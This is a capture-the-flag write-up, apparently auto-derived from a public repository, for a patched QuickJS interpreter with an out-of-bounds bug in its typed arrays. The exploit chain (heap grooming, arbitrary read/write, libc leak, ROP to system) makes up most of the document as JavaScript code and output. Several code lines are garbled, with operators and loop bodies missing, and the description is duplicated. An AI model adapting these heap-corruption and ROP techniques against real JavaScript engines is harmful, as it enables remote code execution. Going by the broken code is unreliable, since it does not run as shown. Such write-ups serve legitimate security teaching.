# PWN#006 — QuickJS typed-array OOB to ROP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A5EE6BD23D4262D0`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN006.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN006.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#006 — 136 points. Get a shell on the remote host and read the flag. The service is a thin wrapper around the QuickJS command-line interpreter. It reads a script from the connection, writes it to /tmp/script..js, and executes qjs with that file. Input is split by a line containing ###RUN###: everything before it is the script, everything after it is fed to the process stdin. The handout ships the exact qjs binary and the Debian glibc 2.42-13 runtime it was built against. The remote process runs as nobody with cwd /challenge; the flag lives at /flag/flag.txt.

## Concept

PWN#006 — 136 points. Get a shell on the remote host and read the flag. The service is a thin wrapper around the QuickJS command-line interpreter. It reads a script from the connection, writes it to /tmp/script..js, and executes qjs with that file. Input is split by a line containing ###RUN###: everything before it is the script, everything after it is fed to the process stdin. The handout ships the exact qjs binary and the Debian glibc 2.42-13 runtime it was built against. The remote process runs as nobody with cwd /challenge; the flag lives at /flag/flag.txt.

## Objective

Reproduce the documented solution for PWN#006 — QuickJS typed-array OOB to ROP and recover the flag.

## Prerequisites

- The wrapper does not pass --std, so the std and os modules are unavailable; only print, console, and scriptArgs exist. import() still goes through the module loader, but syntax-error feedback is too limited to leak files. Since there is no gc() helper, garbage collection has to be forced by allocating a large object and dropping it.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The patch
- The patch (command 2)
- 1. Heap grooming
- 2. Build the OOB window

## Tools

netcat, gdb, file

## Phases

### analysis: The patch

In js_typed_array_constructor, the bounds check for a view over an existing ArrayBuffer is: In the challenge binary the comparison constant is widened by 0x1000: A typed-array view can therefore extend up to 4 KiB past the end of its backing store. Vanilla QuickJS rejects the same construction with RangeError: invalid length. This is the only vulnerability required for the exploit: new Uint8Array(abA, 0, 0x1800) succeeds on an ArrayBuffer(0x800).

```c
if ((offset + (len  abuf->byte_length) {
invalid_length:
    return JS_ThrowRangeError(ctx, "invalid length");
}
```

### analysis: The patch (command 2)

In js_typed_array_constructor, the bounds check for a view over an existing ArrayBuffer is: In the challenge binary the comparison constant is widened by 0x1000: A typed-array view can therefore extend up to 4 KiB past the end of its backing store. Vanilla QuickJS rejects the same construction with RangeError: invalid length. This is the only vulnerability required for the exploit: new Uint8Array(abA, 0, 0x1800) succeeds on an ArrayBuffer(0x800).

```c
if ((offset + (len  abuf->byte_length + 0x1000)
```

### analysis: 1. Heap grooming

Allocate 400 small typed arrays first: This drains the tcache for the 0x20-ish size class, so the JSObject structures allocated later end up in fresh heap memory immediately after the oversized view — inside the 4 KiB OOB window.

```js
let pad = [];
for (let i = 0; i < 400; i++) pad.push(new Uint8Array(8));
```

### analysis: 2. Build the OOB window

oob starts at abA->data and spans 0x1800 bytes: the real 0x800 bytes of the buffer plus 0x1000 bytes of adjacent heap. probe0 is a second view whose JSObject records u.array.u.ptr = abA->data and count = 0x1700; scanning the OOB window for those two values reveals the absolute address A of the backing store.

```js
let abA = new ArrayBuffer(0x800);
new Uint8Array(abA).fill(0xaa);
let oob = new Uint8Array(abA, 0, 0x1800);   // accepted because of the +0x1000 patch
let probe0 = new Uint8Array(abA, 0, 0x1700);
```

**Expected:** reveals the absolute address A of the backing store.

### analysis: 2. Build the OOB window (command 2)

oob starts at abA->data and spans 0x1800 bytes: the real 0x800 bytes of the buffer plus 0x1000 bytes of adjacent heap. probe0 is a second view whose JSObject records u.array.u.ptr = abA->data and count = 0x1700; scanning the OOB window for those two values reveals the absolute address A of the backing store.

```js
let A = 0n;
for (let i = 0; i  0x500000000000n && q < 0x600000000000n) { A = q; break; }
    }
}
```

**Expected:** reveals the absolute address A of the backing store.

### analysis: 3. Arbitrary read/write

Create a second buffer and a view over it, then locate the view's JSObject in the OOB window by its count (0x500) and its data pointer (Qt, which must fall inside the window and point at 0xcc filler): Ot is the offset of tv's JSObject inside the OOB window. Writing to oob[Ot + 0x38] changes tv's element pointer; the elements of tv then alias the target address:

```js
let tgt = new ArrayBuffer(0x500); new Uint8Array(tgt).fill(0xcc);
let tv  = new Uint8Array(tgt, 0, 0x500);

let Ot = -1, Qt = 0n;
for (let i = 0; i  A && q - A < 0x1800n && oob[Number(q - A)] === 0xcc) {
            Ot = i; Qt = q; break;
        }
    }
}
```

### analysis: 3. Arbitrary read/write (command 2)

Create a second buffer and a view over it, then locate the view's JSObject in the OOB window by its count (0x500) and its data pointer (Qt, which must fall inside the window and point at 0xcc filler): Ot is the offset of tv's JSObject inside the OOB window. Writing to oob[Ot + 0x38] changes tv's element pointer; the elements of tv then alias the target address:

```js
function rd64(a) { w64o(Ot + 0x38, a); let r = 0n; for (let i = 7; i >= 0; i--) r = (r >> 0; }
function wr64(a, v) { w64o(Ot + 0x38, a); for (let i = 0; i > BigInt(8 * i)) & 0xffn); }
function restore() { w64o(Ot + 0x38, Qt); }
```

### analysis: 4. libc leak

A 0x500-byte buffer (big) is allocated between tgt and a guard buffer, then dropped. A large allocation (new ArrayBuffer(0x4000000)) forces a GC, and the freed 0x500 chunk lands in the unsorted bin. Its fd/bk pointers — main_arena addresses, i.e. libc + 0x1e7b20 and friends — are written into the chunk data, which is inside the OOB window. The base is recovered by testing each leaked pointer against the known unsorted-bin offsets, requiring a page-aligned result whose first four bytes are the EL

```js
const offs = [0x1e7b20n, 0x1e7b30n, 0x1e7b40n, 0x1e7b50n, 0x1e7b60n, 0x1e7b70n];
for (const [k, _] of freq.entries()) {
    let v = BigInt('0x' + k);
    for (const off of offs) {
        if (((v - off) & 0xfffn) !== 0n) continue;
        let b = v - off;
        if (b = 0x800000000000n) continue;
        if (rd32(b) === 0x464c457f) { libcBase = b; break; }
    }
}
```

### analysis: 6. ROP

The command string is written into the OOB window at A + 0x700, which is a known address. The return slot gets: The script then ends, main returns, and the chain executes system("cat /flag/flag.txt").

**Expected:** [ret]            libc+0x2a9b8   (only if R & 0xf == 8, for 16-byte alignment)
[pop rdi; ret]   libc+0x2a9b7
[arg]            A+0x700
[system]         libc+0x54790

### analysis: Result

The remote process ran as nobody in /challenge, and cat /flag/flag.txt returned the flag above.

**Expected:** A=0x55d4c2a1e800 Ot=0x1a40
libcBase=0x7f6a2c400000
environ=0x7ffd4a9f3c18
R=0x7ffd4a9f3af0
chain k=0 ok
<REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN006.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN006.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
